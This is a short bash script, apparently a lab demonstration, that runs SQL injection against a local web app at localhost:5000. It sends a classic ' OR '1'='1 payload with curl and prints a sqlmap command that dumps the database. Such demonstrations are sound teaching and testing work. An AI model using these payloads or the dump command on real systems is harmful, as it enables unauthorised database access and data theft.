#!/usr/bin/env bash
echo "=== SQL Injection with sqlmap ==="
echo ""
echo "--- Step 1: Normal search ---"
curl -s "http://localhost:5000/api/search?q=admin" | jq .
echo ""
echo "--- Step 2: Manual injection test ---"
curl -s "http://localhost:5000/api/search?q=' OR '1'='1" | jq .
echo ""
echo "--- Step 3: Run sqlmap (automated) ---"
echo "sqlmap -u 'http://localhost:5000/api/search?q=test' --batch --dump"
echo ""
echo "(Run the sqlmap command above manually to see full output)"
